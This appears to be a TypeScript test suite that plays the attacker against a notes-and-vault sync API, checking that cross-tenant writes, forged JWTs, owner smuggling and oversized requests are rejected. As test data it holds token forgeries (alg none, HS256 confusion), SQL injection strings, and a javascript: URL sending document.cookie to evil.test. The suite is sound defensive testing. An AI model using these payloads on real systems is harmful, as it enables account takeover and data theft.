import { beforeEach, describe, expect, it } from 'vitest'
import { SignJWT, UnsecuredJWT } from 'jose'
import { createVerifier } from './auth'
import { handleApi } from './handler'
import { bookmark, createKeys, file, createTestDb, note, PROJECT, task } from './test-utils'
import type { PullResponse, PushResponse } from '../src/services/sync/protocol'

/**
 * Attacker style tests. D1 has no row level security, so every tenant boundary is a WHERE clause
 * in worker/db.ts. These tests act as a second signed in user (B) and try to reach user A's data,
 * then check the database itself, not just the HTTP answer.
 */

let db: D1Database
let keys: Awaited<ReturnType<typeof createKeys>>
let verify: ReturnType<typeof createVerifier>

beforeEach(async () => {
  db = createTestDb()
  keys = await createKeys()
  verify = createVerifier(PROJECT, async () => keys.publicKey)
})

const call = (path: string, token: string | null, body?: unknown, init: { method?: string; headers?: Record<string, string>; raw?: string } = {}) =>
  handleApi(
    new Request(`https://x.test${path}`, {
      method: init.method ?? (body === undefined && init.raw === undefined ? 'GET' : 'POST'),
      headers: { ...(token ? { authorization: `Bearer ${token}` } : {}), 'content-type': 'application/json', ...init.headers },
      body: init.raw ?? (body === undefined ? undefined : JSON.stringify(body)),
    }),
    db,
    verify,
  )
const push = async (token: string, body: Record<string, unknown>) => (await (await call('/api/sync/push', token, { notes: [], folders: [], ...body })).json()) as PushResponse
const pull = async (token: string) => (await (await call('/api/sync/pull?since=0&limit=200', token)).json()) as PullResponse
const row = async (table: string, id: string) => db.prepare(`SELECT * FROM ${table} WHERE id = ?`).bind(id).first<Record<string, unknown>>()

describe('token verification', () => {
  it('rejects an unsigned token (alg none)', async () => {
    const token = new UnsecuredJWT({}).setSubject('user-a').setAudience(PROJECT).setIssuer(`https://securetoken.google.com/${PROJECT}`).setExpirationTime('1h').encode()
    expect((await call('/api/sync/pull', token)).status).toBe(401)
  })
  it('rejects an HS256 token signed with an attacker chosen secret (algorithm confusion)', async () => {
    const token = await new SignJWT({}).setProtectedHeader({ alg: 'HS256' }).setSubject('user-a').setAudience(PROJECT).setIssuer(`https://securetoken.google.com/${PROJECT}`).setExpirationTime('1h').sign(new TextEncoder().encode('guessable secret'))
    expect((await call('/api/sync/pull', token)).status).toBe(401)
  })
  it('rejects a token whose payload was edited after signing', async () => {
    const [h, , s] = (await keys.sign({ sub: 'user-a' })).split('.')
    const forged = Buffer.from(JSON.stringify({ sub: 'user-b', aud: PROJECT, iss: `https://securetoken.google.com/${PROJECT}`, exp: Math.floor(Date.now() / 1000) + 3600 })).toString('base64url')
    expect((await call('/api/sync/pull', `${h}.${forged}.${s}`)).status).toBe(401)
  })
  it('rejects a token with an empty subject, and a non Bearer scheme', async () => {
    expect((await call('/api/sync/pull', await keys.sign({ sub: '' }))).status).toBe(401)
    const res = await handleApi(new Request('https://x.test/api/sync/pull', { headers: { authorization: `Basic ${await keys.sign()}` } }), db, verify)
    expect(res.status).toBe(401)
  })
})

describe('cross tenant access', () => {
  it('B cannot overwrite, delete or read A\'s note, folder or task, and A\'s rows stay byte for byte unchanged', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    const b = await keys.sign({ sub: 'user-b' })
    await push(a, {
      notes: [{ record: note({ id: 'n1', title: 'A note' }), base_rev: 0, meta: {} }],
      folders: [{ record: { id: 'f1', version: 1, created_at: '2026-01-01T00:00:00.000Z', updated_at: '2026-01-01T00:00:00.000Z', deleted_at: null, name: 'A folder', parent_id: null } }],
      tasks: [{ record: task({ id: 't1', title: 'A task' }), fields: {} }],
    })
    const before = { n: await row('notes', 'n1'), f: await row('folders', 'f1'), t: await row('tasks', 't1') }

    const attack = await push(b, {
      notes: [{ record: note({ id: 'n1', title: 'HACKED', content_rev: 99, purged_at: '2026-02-02T00:00:00.000Z' }), base_rev: 0, meta: { purged_at: '2026-02-02T00:00:00.000Z', deleted_at: '2026-02-02T00:00:00.000Z' } }],
      folders: [{ record: { id: 'f1', version: 1, created_at: 'x', updated_at: '2030-01-01T00:00:00.000Z', deleted_at: '2030-01-01T00:00:00.000Z', name: 'HACKED', parent_id: null } }],
      tasks: [{ record: task({ id: 't1', title: 'HACKED' }), fields: { title: 'HACKED', deleted_at: '2030-01-01T00:00:00.000Z' } }],
    })
    expect(attack.notes[0]).toMatchObject({ status: 'rejected', reason: 'forbidden' })
    expect(attack.folders[0]).toMatchObject({ status: 'rejected', reason: 'forbidden' })
    expect(attack.tasks[0]).toMatchObject({ status: 'rejected', reason: 'forbidden' })

    expect({ n: await row('notes', 'n1'), f: await row('folders', 'f1'), t: await row('tasks', 't1') }).toEqual(before)
    expect(await pull(b)).toMatchObject({ notes: [], folders: [], tasks: [], bookmarks: [], files: [], vault_items: [], vault_key: null })
  })

  it('B pointing a note at A\'s folder id never exposes A\'s folder', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    const b = await keys.sign({ sub: 'user-b' })
    await push(a, { folders: [{ record: { id: 'f1', version: 1, created_at: '2026-01-01T00:00:00.000Z', updated_at: '2026-01-01T00:00:00.000Z', deleted_at: null, name: 'A private folder', parent_id: null } }] })
    await push(b, { notes: [{ record: note({ id: 'bn', folder_id: 'f1' }), base_rev: 0, meta: {} }] })
    const seen = await pull(b)
    expect(seen.folders).toEqual([])
    expect(JSON.stringify(seen)).not.toContain('A private folder')
  })

  it('B\'s vault reset and key changes cannot touch A\'s vault or ciphertext', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    const b = await keys.sign({ sub: 'user-b' })
    const record = (key_id: string) => ({
      v: 1, key_id, key_version: 1, updated_at: '2026-01-01T00:00:00.000Z',
      pass: { iv: 'AAAAAAAAAAAAAAAA', ct: 'QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=', kdf: { alg: 'PBKDF2-SHA256', iterations: 600000, salt: 'AAAAAAAAAAAAAAAAAAAAAA==' } },
      recovery: { iv: 'AAAAAAAAAAAAAAAA', ct: 'QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=', kdf: { alg: 'HKDF-SHA256', iterations: 0, salt: 'AAAAAAAAAAAAAAAAAAAAAA==' } },
    })
    const ct = 'QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo='
    await call('/api/vault/key', a, { op: 'create', record: record('a-key') })
    await push(a, { vault_items: [{ record: { id: 'v1', key_id: 'a-key', kind: 'note', version: 0, created_at: '2026-01-01T00:00:00.000Z', updated_at: '2026-01-01T00:00:00.000Z', deleted_at: null, iv: 'AAAAAAAAAAAAAAAA', ct }, base_version: 0 }] })
    await call('/api/vault/key', b, { op: 'create', record: record('b-key') })
    const itemBefore = await row('vault_items', 'v1')
    const keyBefore = await db.prepare('SELECT * FROM vault_keys WHERE owner_id = ?').bind('user-a').first()

    // B names A's key id in every way the API allows.
    const reset = await call('/api/vault/key', b, { op: 'reset', replaces_key_id: 'a-key', record: record('b-new') })
    expect(((await reset.json()) as { status: string }).status).toBe('conflict')
    const takeover = await push(b, { vault_items: [{ record: { id: 'v1', key_id: 'b-key', kind: 'note', version: 0, created_at: 'x', updated_at: 'x', deleted_at: '2030-01-01T00:00:00.000Z', iv: 'AAAAAAAAAAAAAAAA', ct }, base_version: 1 }] })
    expect(takeover.vault_items[0]).toMatchObject({ status: 'rejected', reason: 'forbidden' })
    // A real reset by B deletes only B's old items.
    await call('/api/vault/key', b, { op: 'reset', replaces_key_id: 'b-key', record: record('b-new') })

    expect(await row('vault_items', 'v1')).toEqual(itemBefore)
    expect(await db.prepare('SELECT * FROM vault_keys WHERE owner_id = ?').bind('user-a').first()).toEqual(keyBefore)
    expect((await pull(a)).vault_items).toHaveLength(1)
  })

  it('does not let a body field, query string or header choose the owner', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    const res = await call('/api/sync/push?owner_id=user-b', a, { notes: [{ record: { ...note({ id: 'n1' }), owner_id: 'user-b' }, base_rev: 0, meta: {} }], folders: [], owner_id: 'user-b' }, { headers: { 'x-user-id': 'user-b' } })
    expect(res.status).toBe(200)
    expect((await row('notes', 'n1'))?.owner_id).toBe('user-a')
  })
})

describe('injection and abuse', () => {
  it('stores SQL looking text as plain text and keeps every table intact', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    const evil = `'); DROP TABLE notes; --`
    await push(a, { notes: [{ record: note({ id: 'n1', title: evil, plain_text: evil, tags: [evil] }), base_rev: 0, meta: {} }] })
    expect((await pull(a)).notes[0].title).toBe(evil)
    expect(await row('notes', 'n1')).not.toBeNull()
    // Ids are restricted to a safe alphabet, so they can never carry SQL.
    const bad = await push(a, { notes: [{ record: note({ id: `x' OR '1'='1` }), base_rev: 0, meta: {} }] })
    expect(bad.notes[0].status).toBe('rejected')
  })

  it('refuses oversized bodies, oversized batches, wrong methods and malformed JSON', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    expect((await call('/api/sync/push', a, undefined, { raw: 'x'.repeat(6_000_001) })).status).toBe(413)
    expect((await call('/api/sync/push', a, undefined, { raw: '{"notes":' })).status).toBe(400)
    const many = Array.from({ length: 51 }, (_, i) => ({ record: note({ id: `n${i}` }), base_rev: 0, meta: {} }))
    expect((await call('/api/sync/push', a, { notes: many, folders: [] })).status).toBe(413)
    expect((await call('/api/sync/push', a, undefined, { method: 'GET' })).status).toBe(405)
    expect((await call('/api/sync/pull', a, {}, { method: 'POST' })).status).toBe(405)
  })

  it('rejects pull parameters that are not whole numbers, and clamps the page size', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    expect((await call('/api/sync/pull?since=-1', a)).status).toBe(400)
    expect((await call('/api/sync/pull?since=abc', a)).status).toBe(400)
    expect((await call('/api/sync/pull?limit=1e9', a)).status).toBe(200)
  })

  it('answers errors with short JSON codes only, never stack traces or SQL', async () => {
    const res = await call('/api/sync/push', await keys.sign(), undefined, { raw: 'not json' })
    const text = await res.text()
    expect(text).toBe('{"error":"bad_json"}')
    expect(res.headers.get('x-content-type-options')).toBe('nosniff')
    expect(res.headers.get('access-control-allow-origin')).toBeNull()
  })
})

describe('bookmarks', () => {
  it('B cannot overwrite, delete or read A\'s bookmark, and the row stays byte for byte unchanged', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    const b = await keys.sign({ sub: 'user-b' })
    await push(a, { bookmarks: [{ record: bookmark({ id: 'bm1', title: 'A private link', note: 'secret reason' }), fields: {} }] })
    const before = await row('bookmarks', 'bm1')
    const attack = await push(b, {
      bookmarks: [{ record: bookmark({ id: 'bm1', title: 'HACKED', url: 'https://evil.test/' }), fields: { title: 'HACKED', url: 'https://evil.test/', deleted_at: '2030-01-01T00:00:00.000Z' } }],
    })
    expect(attack.bookmarks[0]).toMatchObject({ status: 'rejected', reason: 'forbidden' })
    expect(await row('bookmarks', 'bm1')).toEqual(before)
    expect((await pull(b)).bookmarks).toEqual([])
    expect((await pull(a)).bookmarks[0]).toMatchObject({ title: 'A private link', note: 'secret reason' })
  })

  it('cannot claim a bookmark for another user by smuggling an owner', async () => {
    const b = await keys.sign({ sub: 'user-b' })
    const res = await push(b, { bookmarks: [{ record: { ...bookmark({ id: 'bm2' }), owner_id: 'user-a' }, fields: {} }] })
    expect(res.bookmarks[0]).toMatchObject({ status: 'rejected', reason: 'invalid' })
    expect(await row('bookmarks', 'bm2')).toBeNull()
  })

  it('stores a hostile looking title as plain text, never as SQL', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    const title = "x'); DROP TABLE bookmarks;--"
    await push(a, { bookmarks: [{ record: bookmark({ id: 'bm3', title }), fields: {} }] })
    expect((await row('bookmarks', 'bm3'))?.title).toBe(title)
    expect((await pull(a)).bookmarks).toHaveLength(1)
  })

  it('refuses scripting addresses even when the request is signed in and well formed', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    for (const url of ['javascript:fetch("//evil.test?c="+document.cookie)', 'data:text/html;base64,PHNjcmlwdD4=', 'file:///etc/passwd']) {
      const res = await push(a, { bookmarks: [{ record: bookmark({ id: 'bm4', url }), fields: {} }] })
      expect(res.bookmarks[0]).toMatchObject({ status: 'rejected' })
    }
    expect(await row('bookmarks', 'bm4')).toBeNull()
  })
})


describe('files', () => {
  it("B cannot overwrite, delete or read A's file details, and the row stays byte for byte unchanged", async () => {
    const a = await keys.sign({ sub: 'user-a' })
    const b = await keys.sign({ sub: 'user-b' })
    await push(a, { files: [{ record: file({ id: 'file-0001', name: 'passport-scan.png' }), fields: {} }] })
    const before = await row('files', 'file-0001')
    const attack = await push(b, {
      files: [{ record: file({ id: 'file-0001', name: 'HACKED' }), fields: { name: 'HACKED', deleted_at: '2030-01-01T00:00:00.000Z' } }],
    })
    expect(attack.files?.[0]).toMatchObject({ status: 'rejected', reason: 'forbidden' })
    expect(await row('files', 'file-0001')).toEqual(before)
    expect((await pull(b)).files).toEqual([])
    expect((await pull(a)).files?.[0]).toMatchObject({ name: 'passport-scan.png' })
  })

  it('cannot claim a file for another user by smuggling an owner', async () => {
    const b = await keys.sign({ sub: 'user-b' })
    const res = await push(b, { files: [{ record: { ...file({ id: 'file-0002' }), owner_id: 'user-a' }, fields: {} }] })
    expect(res.files?.[0]).toMatchObject({ status: 'rejected', reason: 'invalid' })
    expect(await row('files', 'file-0002')).toBeNull()
  })

  it('keeps a file name that looks like SQL as plain text', async () => {
    const a = await keys.sign({ sub: 'user-a' })
    const name = "x'); DROP TABLE files;--.png"
    await push(a, { files: [{ record: file({ id: 'file-0003', name }), fields: {} }] })
    expect((await row('files', 'file-0003'))?.name).toBe(name)
    expect((await pull(a)).files).toHaveLength(1)
  })
})
